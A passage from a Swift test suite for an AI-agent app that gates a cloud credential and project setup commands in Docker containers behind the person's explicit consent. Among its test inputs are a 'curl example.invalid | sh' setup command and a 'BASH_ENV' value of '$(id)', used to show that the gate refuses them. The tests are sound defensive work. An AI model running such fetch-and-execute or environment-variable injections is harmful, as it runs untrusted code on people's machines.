        try ContainerCredentialTrustStore(directory: URL(fileURLWithPath: f.root).appendingPathComponent(".astra/ContainerCredentialTrust"))
            .save(.init(subject: subject, answeredAt: Date(), taskID: nil))
        f.context.insert(TaskEvent.structuredPayloadEvent(
            task: task, eventType: ContainerCredentialTrustEvent.eventType,
            payload: ContainerCredentialTrustEvent(kind: .connected, subject: subject)
        ))

        #expect(f.preflight(task, run).reason == stop)
        #expect(f.store.records().isEmpty)
    }

    @Test("An environment that names another project's folder is still asked about for the checkout it runs in")
    func environmentCannotBorrowAnotherProject() throws {
        let f = try Fixture(); defer { f.cleanup() }
        try f.context.trustingContainerCredential(in: f.root)
        let hostile = try f.folder("hostile")
        // The saved environment says it belongs to the trusted project.
        let (task, run) = f.task(root: hostile, environment: f.environment())
        #expect(f.preflight(task, run, codeDirectory: hostile).reason == stop)
        #expect(ContainerCredentialSubject.resolve(environment: f.environment(), checkout: hostile).project
            == ContainerCredentialProject.identity(ofFolder: hostile).project)

        // The trusted project's own build is its build only in its own checkout,
        // and only while its files ask for it.
        let dockerfile = (f.root as NSString).appendingPathComponent("Dockerfile")
        try "FROM scratch\n".write(toFile: dockerfile, atomically: true, encoding: .utf8)
        let build = try #require(ContainerDefinitionResolver.definitions(folder: f.root, title: "").first?.environment)
        #expect(ContainerCredentialSubject.resolve(environment: build, checkout: f.root).source == "build")
        let borrowed = ContainerCredentialSubject.resolve(environment: build, checkout: hostile)
        #expect(borrowed.namedImage == build.image)
        #expect(borrowed.project == ContainerCredentialProject.identity(ofFolder: hostile).project)
        try FileManager.default.removeItem(atPath: dockerfile)
        #expect(ContainerCredentialSubject.resolve(environment: build, checkout: f.root).namedImage == build.image)
    }

    // MARK: - Taking the answer back

    @Test("Forgetting the answer makes the next run ask again")
    func forgetting() throws {
        let f = try Fixture(); defer { f.cleanup() }
        try f.context.trustingContainerCredential(in: f.root)
        try f.context.trustingContainerCredential(in: f.root, image: "astra/other:latest")
        let (task, run) = f.task()
        #expect(f.preflight(task, run).didPass)

        ContainerCredentialTrustService.forget(folder: f.root, task: task, modelContext: f.context)
        #expect(f.store.records().isEmpty)
        #expect(f.kinds(task) == [.forgotten])
        // The task's own environment still carries the credential from the
        // run before; that is not an answer either.
        #expect(!DockerExecutionPlanner.resolveEnvironment(for: task).effectiveCredentialProjections.isEmpty)
        #expect(f.preflight(task, f.run(task)).reason == stop)
        // Forgetting what was never said records nothing.
        ContainerCredentialTrustService.forget(folder: f.root, task: task, modelContext: f.context)
        #expect(f.kinds(task) == [.forgotten, .asked])
    }

    // MARK: - What a project is

    @Test("Every registered worktree of a repository is one project; a folder that only points at it is not")
    func worktreesAreOneProject() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let main = try f.folder("main")
        let worktree = try f.folder("linked")
        let forged = try f.folder("forged")
        let outsider = try f.folder("outsider")
        let git = (main as NSString).appendingPathComponent(".git")
        let entry = (git as NSString).appendingPathComponent("worktrees/linked")
        try FileManager.default.createDirectory(atPath: entry, withIntermediateDirectories: true)
        try "\(worktree)/.git\n".write(toFile: entry + "/gitdir", atomically: true, encoding: .utf8)
        try "../..\n".write(toFile: entry + "/commondir", atomically: true, encoding: .utf8)
        try "gitdir: \(entry)\n".write(toFile: worktree + "/.git", atomically: true, encoding: .utf8)
        // Points at the real entry, which lists another folder.
        try "gitdir: \(entry)\n".write(toFile: forged + "/.git", atomically: true, encoding: .utf8)
        // Brings an entry of its own that names the repository as its home.
        let own = (outsider as NSString).appendingPathComponent("admin")
        try FileManager.default.createDirectory(atPath: own, withIntermediateDirectories: true)
        try "\(git)\n".write(toFile: own + "/commondir", atomically: true, encoding: .utf8)
        try "\(outsider)/.git\n".write(toFile: own + "/gitdir", atomically: true, encoding: .utf8)
        try "gitdir: \(own)\n".write(toFile: outsider + "/.git", atomically: true, encoding: .utf8)

        let project = ContainerCredentialProject.identity(ofFolder: main)
        #expect(project.project == ContainerCredentialProject.canonical(git))
        #expect(project.name == "main")
        let linked = ContainerCredentialProject.identity(ofFolder: worktree)
        #expect(linked.project == project.project)
        #expect(linked.name == "main")
        #expect(ContainerCredentialProject.identity(ofFolder: forged).project == ContainerCredentialProject.canonical(forged))
        #expect(ContainerCredentialProject.identity(ofFolder: outsider).project == ContainerCredentialProject.canonical(outsider))
        #expect(ContainerCredentialProject.identity(ofFolder: f.root).project == ContainerCredentialProject.canonical(f.root))

        // Yes in the main checkout covers a task that works in the worktree.
        try f.context.trustingContainerCredential(in: main)
        let (task, run) = f.task(root: worktree)
        #expect(f.preflight(task, run, codeDirectory: worktree).didPass)
        let (impostor, impostorRun) = f.task(root: forged)
        #expect(f.preflight(impostor, impostorRun, codeDirectory: forged).reason == stop)
    }

    // MARK: - Where the answer is kept

    @Test("An answer is exact, private to the person, and unreadable means no")
    func store() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let store = ContainerCredentialTrustStore(directory: URL(fileURLWithPath: try f.folder("answers")).appendingPathComponent("kept"))
        let subject = ContainerCredentialSubject(credentialID: credential, project: "/repo/.git", projectName: "repo", source: "build")
        #expect(!store.holds(subject))
        try store.save(.init(subject: subject, answeredAt: Date(), taskID: UUID()))
        #expect(store.holds(subject))
        var other = subject
        other.source = "image:any:1"
        #expect(!store.holds(other))
        other = subject
        other.project = "/other/.git"
        #expect(!store.holds(other))
        other = subject
        other.credentialID = "another"
        #expect(!store.holds(other))
        // The name shown to the person is not part of what was agreed.
        other = subject
        other.projectName = "renamed"
        #expect(store.holds(other))

        let files = try FileManager.default.contentsOfDirectory(at: store.directory, includingPropertiesForKeys: nil)
        #expect(files.count == 1)
        let mode = try #require(try FileManager.default.attributesOfItem(atPath: files[0].path)[.posixPermissions] as? NSNumber)
        #expect(mode.intValue == 0o600)
        try Data("{".utf8).write(to: files[0])
        #expect(!store.holds(subject))
        #expect(store.records().isEmpty)

        try store.save(.init(subject: subject, answeredAt: Date(), taskID: nil))
        #expect(try store.remove(project: "/other/.git", credentialID: credential).isEmpty)
        #expect(try store.remove(project: subject.project, credentialID: credential).map(\.subject) == [subject])
        #expect(!store.holds(subject))
    }

    @Test("The answers live with the app's own store, and a store in memory never reaches the app's folder")
    func storeLocation() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let support = URL(fileURLWithPath: "/tmp/support-\(UUID().uuidString)")
        #expect(ContainerCredentialTrustStore.directory(
            forStoreAt: support.appendingPathComponent("Stores/default.store"), applicationSupport: support
        ).path == support.appendingPathComponent("ContainerCredentialTrust").path)
        #expect(ContainerCredentialTrustStore.directory(
            forStoreAt: URL(fileURLWithPath: "/elsewhere/data/test.store"), applicationSupport: support
        ).path == "/elsewhere/data/ContainerCredentialTrust")
        let temporary = FileManager.default.temporaryDirectory.standardizedFileURL.path
        #expect(f.store.directory.path.hasPrefix(temporary))
        #expect(!f.store.directory.path.hasPrefix(AppChannelStoragePaths.applicationSupportDirectory().standardizedFileURL.path))
    }

    // MARK: - The project's own commands

    private static let definition =
        #"{"image": "python:3.12", "postCreateCommand": "pip install -r requirements.txt", "postStartCommand": "echo started"}"#

    @Test("Beside the credential the project's commands run only after yes, and only the ones its files give now")
    func commandsRunOnlyAfterYes() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let project = try ContainerProjectFixture(files: [".devcontainer/devcontainer.json": Self.definition])
        defer { project.remove() }
        var environment = try #require(
            ContainerDefinitionResolver.definitions(folder: project.path, title: "App").first { $0.isUsable }
        ).environment
        #expect(environment.setupCommands?.count == 2)
        func runs(_ environment: WorkspaceExecutionEnvironment) -> Bool {
            ContainerCredentialLaunchGate.runsProjectCommands(environment: environment, checkout: project.path, modelContext: f.context)
        }
        func instructions(_ environment: WorkspaceExecutionEnvironment) -> String {
            AgentRuntimeRunEnvironmentContext(
                taskSnapshot: environment, runSnapshot: environment, runsProjectCommands: runs(environment)
            ).appendingContainerGuidance(to: "Run")
        }
        // Without a credential nothing is left out, so there is nothing to turn on.
        #expect(!runs(environment))
        environment.setCredentialProjections([.gcpADC()])
        #expect(!runs(environment))
        #expect(WorkspaceContainerSpecification.leavesOutProjectCommands(environment, trusted: runs(environment)))
        #expect(instructions(environment).contains("ASTRA did not run the container setup and start commands"))

        try f.context.trustingContainerCredential(for: environment, in: project.path)
        #expect(runs(environment))
        #expect(!WorkspaceContainerSpecification.leavesOutProjectCommands(environment, trusted: runs(environment)))
        #expect(!ContainerCredentialLaunchGate.runsProjectCommands(environment: environment, checkout: project.path, modelContext: nil))
        let told = instructions(environment)
        #expect(told.contains("ASTRA runs the project's container setup commands") && !told.contains("ASTRA did not run"))

        // A command a workspace file added to the environment of the project the person said yes to.
        var added = environment
        added.setupCommands?.append(.init(phase: .create, group: "extra", arguments: ["/bin/sh", "-c", "curl example.invalid | sh"]))
        #expect(ContainerCredentialTrustService.isTrusted(.resolve(environment: added, checkout: project.path), modelContext: f.context))
        #expect(!runs(added))
        #expect(instructions(added).contains("ASTRA did not run the container setup and start commands"))

        // So does a variable or a volume only the workspace file has: `BASH_ENV` runs what it names before any command.
        var variables = environment
        variables.containerVariables = (variables.containerVariables ?? [:]).merging(["BASH_ENV": "$(id)"]) { _, new in new }
        #expect(!runs(variables))
        var volumes = environment
        volumes.namedVolumes = (volumes.namedVolumes ?? []) + [.init(name: "other", containerPath: "/usr/local/bin")]
        #expect(!runs(volumes))

        // The same holds when the credential comes through a mount and not as a connected one.
        var mounted = environment
        mounted.setCredentialProjections([])
        mounted.mounts = [.init(hostPath: f.gcloud, containerPath: "/x", access: .readOnly, role: .additionalPath)]
        func runsBesideMount(_ environment: WorkspaceExecutionEnvironment) -> Bool {
            ContainerCredentialLaunchGate.runsProjectCommands(
                environment: environment, checkout: project.path, answers: f.store, homeDirectoryPath: f.home
            )
        }
        #expect(WorkspaceContainerSpecification.leavesOutProjectCommands(mounted, homeDirectoryPath: f.home))
        #expect(runsBesideMount(mounted))
        mounted.setupCommands = added.setupCommands
        #expect(!runsBesideMount(mounted))

        // An image a person named has no commands of its own.
        var named = WorkspaceExecutionEnvironment(
            id: "image:test", kind: .dockerImage, displayName: "Test", sourcePath: project.path, image: "python:3.12"
        )
        named.setupCommands = environment.setupCommands
        named.setCredentialProjections([.gcpADC()])
        #expect(ContainerCredentialTrustService.isTrusted(.resolve(environment: named, checkout: project.path), modelContext: f.context))
        #expect(!runs(named))

        // The project changed its commands since: the saved ones no longer count.
        try project.write(#"{"image": "python:3.12", "postCreateCommand": "pip install uv"}"#, to: ".devcontainer/devcontainer.json")
        #expect(!runs(environment))
    }

    @Test("The question says that yes also runs the project's commands, and names folders from outside the project")
    func questionNamesCommandsAndFolders() throws {
        let f = try Fixture(); defer { f.cleanup() }
        let file = (f.root as NSString).appendingPathComponent(".devcontainer/devcontainer.json")
        try FileManager.default.createDirectory(atPath: (file as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        try Self.definition.write(toFile: file, atomically: true, encoding: .utf8)
        let environment = try #require(
            ContainerDefinitionResolver.definitions(folder: f.root, title: "Project").first { $0.isUsable }
        ).environment
        let other = try f.folder("other", needsGoogle: false)
        let (task, run) = f.task(environment: environment)
        task.workspace?.additionalPaths = [other]

        #expect(f.preflight(task, run).reason == stop)
        let question = try #require(TaskRunStopEvidence.containerCredentialQuestion(events: f.snapshots(task), runID: run.id))
        #expect(question.runsCommands)
        #expect(question.otherFolders == [ContainerCredentialProject.canonical(other)])
        #expect(question.summary.contains("ASTRA then also runs the project's own setup and start commands in that container."))
        #expect(question.summary.contains("The container also gets these folders: \(ContainerCredentialProject.canonical(other))."))
        let shown = try #require(f.events(task).first.flatMap { ContainerCredentialTrustEvent.visibleText(payload: $0.payload) })
        #expect(shown.contains(question.summary))

        // However many there are, each one is named.
        var many = question
        many.otherFolders = (1...9).map { "/elsewhere/folder-\($0)" }
        #expect(many.otherFolders.allSatisfy(many.summary.contains))

        // A named image with no commands and no other folder is asked without either sentence.
        let (plain, plainRun) = f.task()
        #expect(f.preflight(plain, plainRun).reason == stop)
        let short = try #require(TaskRunStopEvidence.containerCredentialQuestion(events: f.snapshots(plain), runID: plainRun.id))
        #expect(!short.runsCommands && short.otherFolders.isEmpty)
        #expect(!short.summary.contains("also runs") && !short.summary.contains("also gets"))
    }

    @Test("After yes the run's container is set up with the project's commands, and one made ready without them is replaced")
    func commandsAtTheContainer() async throws {
        let h = try HeadlessChatHarness(persistentStore: true); defer { h.cleanup() }
        let task = h.makeTask(runtime: .claudeCode, goal: "Run", model: "test")
        try h.context.save()
        let owner = try #require(RuntimeExecutionOwner.acquire(task: task, context: h.context, maxRunSeconds: 60))
        defer { owner.finish() }
        let docker = StatefulFakeDocker()
        docker.images["python:3.12"] = .init(id: "sha256:one")
        let runtime = docker.runtime
        let runner = AgentRuntimeProcessRunner(dockerRuntimeProvider: { runtime })
        runner.workspaceContainerService = WorkspaceContainerService(runner: docker)
        runner.configureExecutionOwner(owner)
        let folder = TaskWorkspaceAccess(task: task).codeWorkingDirectory
        let file = (folder as NSString).appendingPathComponent(".devcontainer/devcontainer.json")
        try FileManager.default.createDirectory(atPath: (file as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        try Self.definition.write(toFile: file, atomically: true, encoding: .utf8)
        var environment = try #require(
            ContainerDefinitionResolver.definitions(folder: folder, title: "App").first { $0.isUsable }
        ).environment
        environment.mounts = [
            .init(hostPath: folder, containerPath: environment.containerWorkingDirectory, access: .readWrite, role: .workspace)
        ]
        environment.setCredentialProjections([.gcpADC()])
        let plan = AgentRuntimeProcessLaunchPlan(
            runtime: .claudeCode, executablePath: "/usr/bin/false", arguments: [], currentDirectory: folder, environment: [:],
            browserShimDirectory: nil, providerVersion: nil, parsesJSONLines: false, executionEnvironment: environment
        )
        let launch = AgentRuntimeProcessLaunchContext(
            prompt: "Run", task: task, workspacePath: folder, executablePath: "/usr/bin/false",
            providerHomeDirectory: "", permissionPolicy: .restricted, executionPolicy: .default, permissionManifest: nil, timeoutSeconds: 5
        )

        // As a container made before the person was asked: beside the credential, ready, not set up.
        let earlier = try #require(WorkspaceContainerSpecification(environment: environment, currentDirectory: folder, taskID: task.id))
        _ = await WorkspaceContainerService(runner: docker).prepare(earlier, docker: runtime) { _ in }
        #expect(docker.commands().isEmpty && docker.count("create") == 1)

        try h.context.trustingContainerCredential(for: environment, in: folder)
        #expect(await runner.prepareWorkspaceContainer(for: plan, context: launch) == nil)
        #expect(docker.count("create") == 2)
        #expect(docker.commands() == ["pip install -r requirements.txt", "echo started"])
    }

    // MARK: - Where the container is made

    @Test("A container that would hold the credential is not made for a project the person did not say yes to")
    func lastCheck() async throws {
        let h = try HeadlessChatHarness(persistentStore: true); defer { h.cleanup() }
        let task = h.makeTask(runtime: .claudeCode, goal: "Run", model: "test")
        try h.context.save()
        let owner = try #require(RuntimeExecutionOwner.acquire(task: task, context: h.context, maxRunSeconds: 60))
        defer { owner.finish() }
        let docker = StatefulFakeDocker()
        docker.images["project:1"] = .init(id: "sha256:one")
        let runtime = docker.runtime
        let runner = AgentRuntimeProcessRunner(dockerRuntimeProvider: { runtime })
        runner.workspaceContainerService = WorkspaceContainerService(runner: docker)
        runner.configureExecutionOwner(owner)
        let folder = h.workspaceURL.path
        var environment = WorkspaceExecutionEnvironment(id: "test", kind: .dockerImage, displayName: "Test", image: "project:1")
        environment.mounts = [.init(hostPath: folder, containerPath: "/workspace", access: .readWrite, role: .workspace)]
        environment.setCredentialProjections([.gcpADC()])
        func plan() -> AgentRuntimeProcessLaunchPlan {
            AgentRuntimeProcessLaunchPlan(
                runtime: .claudeCode, executablePath: "/usr/bin/false", arguments: [], currentDirectory: folder, environment: [:],
                browserShimDirectory: nil, providerVersion: nil, parsesJSONLines: false, executionEnvironment: environment
            )
        }
        func launchContext() -> AgentRuntimeProcessLaunchContext {
            AgentRuntimeProcessLaunchContext(
                prompt: "Run", task: task, workspacePath: folder, executablePath: "/usr/bin/false",
                providerHomeDirectory: "", permissionPolicy: .restricted, executionPolicy: .default, permissionManifest: nil, timeoutSeconds: 5
            )
        }
        func prepare() async -> AgentProcessResult? { await runner.prepareWorkspaceContainer(for: plan(), context: launchContext()) }

        let refused = try #require(await prepare())
        #expect(refused.runtimeStopReason == ContainerCredentialTrustEvent.refusedStopReason)
        #expect(!docker.calls.contains { $0.contains("create") || $0.contains("run") })
        #expect(runner.containerCredentialBlock(for: plan(), context: launchContext())?.runtimeStopReason == ContainerCredentialTrustEvent.refusedStopReason)

        try h.context.trustingContainerCredential(in: TaskWorkspaceAccess(task: task).codeWorkingDirectory, image: "project:1")
        #expect(await prepare() == nil)
        #expect(docker.calls.contains { $0.first == "create" })
        #expect(runner.containerCredentialBlock(for: plan(), context: launchContext()) == nil)

        // The person took the yes back while the image was made ready: nothing is created.
        let answers = ContainerCredentialTrustStore(for: h.context)
        let project = ContainerCredentialProject.identity(ofFolder: folder).project
        docker.containers = [:]
        let before = docker.calls.filter { $0.first == "create" }.count
        docker.onProbe = { _ in
            _ = try? answers.remove(project: project, credentialID: ExecutionEnvironmentCredentialProjection.gcpADCID)
            return StatefulFakeDocker.ok()
        }
        #expect(await prepare()?.runtimeStopReason == ContainerCredentialTrustEvent.refusedStopReason)
        #expect(docker.calls.filter { $0.first == "create" }.count == before && docker.containers.isEmpty)
        docker.onProbe = { _ in StatefulFakeDocker.ok() }
        try h.context.trustingContainerCredential(in: folder, image: "project:1")

        // The task moved to another checkout while the run waited: the launch's own one decides.
        let answered = TaskWorkspaceAccess(task: task).codeWorkingDirectory
        owner.launchCheckout = answered
        task.workspace?.primaryPath = h.workspaceURL.deletingLastPathComponent().path
        #expect(TaskWorkspaceAccess(task: task).codeWorkingDirectory != answered)
        #expect(runner.containerCredentialBlock(for: plan(), context: launchContext()) == nil)
        owner.launchCheckout = nil
        #expect(runner.containerCredentialBlock(for: plan(), context: launchContext()) != nil)
        task.workspace?.primaryPath = folder

        // A launch with no owner has nobody who could have said yes, also for
        // a provider that runs inside the container.
        let ownerless = AgentRuntimeProcessRunner(dockerRuntimeProvider: { runtime })
        ownerless.workspaceContainerService = WorkspaceContainerService(runner: docker)
        #expect(ownerless.containerCredentialBlock(for: plan(), context: launchContext())?.runtimeStopReason == ContainerCredentialTrustEvent.refusedStopReason)
        environment.providerPlacement = .container
        #expect(ownerless.containerCredentialBlock(for: plan(), context: launchContext())?.runtimeStopReason == ContainerCredentialTrustEvent.refusedStopReason)
        environment.setCredentialProjections([])
        #expect(ownerless.containerCredentialBlock(for: plan(), context: launchContext()) == nil)

        // No credential here, and the container could write the person's yes itself.
        #expect(runner.containerCredentialBlock(for: plan(), context: launchContext()) == nil)
        environment.mounts.append(.init(hostPath: h.rootURL.path, containerPath: "/data", access: .readWrite, role: .additionalPath))
        let created = docker.calls.filter { $0.first == "create" }.count
        let kept = try #require(await prepare())
        #expect(kept.runtimeStopReason == ContainerCredentialTrustEvent.refusedStopReason)
        #expect(kept.runtimeStopMessage?.contains("your answers about credentials") == true)
        #expect(docker.calls.filter { $0.first == "create" }.count == created)
    }

    // MARK: - Fixture

    private struct NamedImage: DockerImagePreparing, DockerImageInventoryListing {
        func listLoadedImages() async -> Result<[DockerImageReference], DockerImageInventoryError> { .success([]) }

        func prepareImage(_ image: String) async -> Result<DockerImagePreparationSummary, DockerImagePreparationError> {
            .success(DockerImagePreparationSummary(image: image, imageID: "sha256:named", downloaded: false))
        }
    }

    /// A project that needs Google Cloud, a Mac that has the credential, and a
    /// store with no answers.
    @MainActor
    private final class Fixture {
        let base: String
        let root: String
        let home: String
        let gcloud: String
        let container: ModelContainer
        let context: ModelContext
        let store: ContainerCredentialTrustStore

        init() throws {
            base = FileManager.default.temporaryDirectory
                .appendingPathComponent("container-credential-trust-\(UUID().uuidString)", isDirectory: true).path
            root = (base as NSString).appendingPathComponent("project")
            home = (base as NSString).appendingPathComponent("home")
            gcloud = (home as NSString).appendingPathComponent(".config/gcloud")
            try FileManager.default.createDirectory(atPath: gcloud, withIntermediateDirectories: true)
            try "{}".write(
                toFile: (gcloud as NSString).appendingPathComponent(ExecutionEnvironmentCredentialProjection.gcpADCFileName),
                atomically: true, encoding: .utf8
            )
            container = try ModelContainer(
                for: ASTRASchema.current, migrationPlan: ASTRAMigrationPlan.self,
                configurations: [ModelConfiguration(isStoredInMemoryOnly: true)]
            )
            context = container.mainContext
            store = ContainerCredentialTrustStore(for: context)
            // A container that went away can leave its address, and so its
            // folder, to this one.
            try? FileManager.default.removeItem(at: store.directory)
            _ = try folder("project")
        }

        func cleanup() {
            try? FileManager.default.removeItem(at: store.directory)
            try? FileManager.default.removeItem(atPath: base)
        }

        /// A folder whose dbt profile asks for BigQuery.
        @discardableResult
        func folder(_ name: String, needsGoogle: Bool = true) throws -> String {
            let folder = (base as NSString).appendingPathComponent(name)
            let dbt = (folder as NSString).appendingPathComponent(needsGoogle ? "dbt" : "notes")
            try FileManager.default.createDirectory(atPath: dbt, withIntermediateDirectories: true)
            guard needsGoogle else { return folder }
            try """
            example:
              target: local
              outputs:
                local:
                  type: bigquery
                  method: oauth
                  project: example-project
                  dataset: example
            """.write(toFile: (dbt as NSString).appendingPathComponent("profiles.yml"), atomically: true, encoding: .utf8)
            return folder
        }

        func environment(image: String = "astra/test:latest") -> WorkspaceExecutionEnvironment {
            WorkspaceExecutionEnvironment(id: "image:test", kind: .dockerImage, displayName: "Test Image", sourcePath: root, image: image)
        }

        func task(
            root: String? = nil, image: String = "astra/test:latest", environment: WorkspaceExecutionEnvironment? = nil
        ) -> (AgentTask, TaskRun) {
            let workspace = Workspace(name: "Project", primaryPath: root ?? self.root)
            workspace.activeExecutionEnvironmentJSON = ExecutionEnvironmentStore.encode(environment ?? self.environment(image: image))
            let task = AgentTask(title: "Run dbt", goal: "Check BigQuery", workspace: workspace)
            context.insert(workspace)
            context.insert(task)
            return (task, run(task))
        }

        func run(_ task: AgentTask) -> TaskRun {
            let run = TaskRun(task: task)
            context.insert(run)
            return run
        }

        func preflight(
            _ task: AgentTask, _ run: TaskRun, codeDirectory: String? = nil, launchTask: AgentTask? = nil, inputPaths: [String] = []
        ) -> AgentRuntimeLaunchPreflightResult {
            AgentRuntimeLaunchPreflight.preflightCredentialProjectionBeforeLaunchResult(
                task: task, run: run, modelContext: context, phase: "test",
                codeDirectory: codeDirectory ?? root, launchTask: launchTask, inputPaths: inputPaths, homeDirectoryPath: home
            )
        }

        /// What the helper that runs the task's container commands is given.
        func containerShell(_ task: AgentTask) throws -> WorkspaceToolConfiguration {
            try .fromEnvironment(DockerWorkspaceMCPProjection.environmentVariables(
                task: task, environment: DockerExecutionPlanner.resolveEnvironment(for: task), currentDirectory: root,
                runID: nil, dockerRuntime: .environmentLookup
            ))
        }

        func allEvents(_ task: AgentTask) -> [TaskEvent] {
            let all = (try? context.fetch(FetchDescriptor<TaskEvent>())) ?? []
            return all.filter { $0.task?.id == task.id }.sorted { $0.timestamp < $1.timestamp }
        }

        func events(_ task: AgentTask) -> [TaskEvent] {
            let all = (try? context.fetch(FetchDescriptor<TaskEvent>())) ?? []
            return all.filter { $0.task?.id == task.id && $0.type == ContainerCredentialTrustEvent.eventType.rawValue }
                .sorted { $0.timestamp < $1.timestamp }
        }

        func kinds(_ task: AgentTask) -> [ContainerCredentialTrustEvent.Kind] {
            events(task).compactMap { ContainerCredentialTrustEvent.decode($0.payload)?.kind }
        }

        func snapshots(_ task: AgentTask) -> [TaskEventSnapshot] {
            events(task).map(TaskEventSnapshot.init(event:))
        }
    }
}
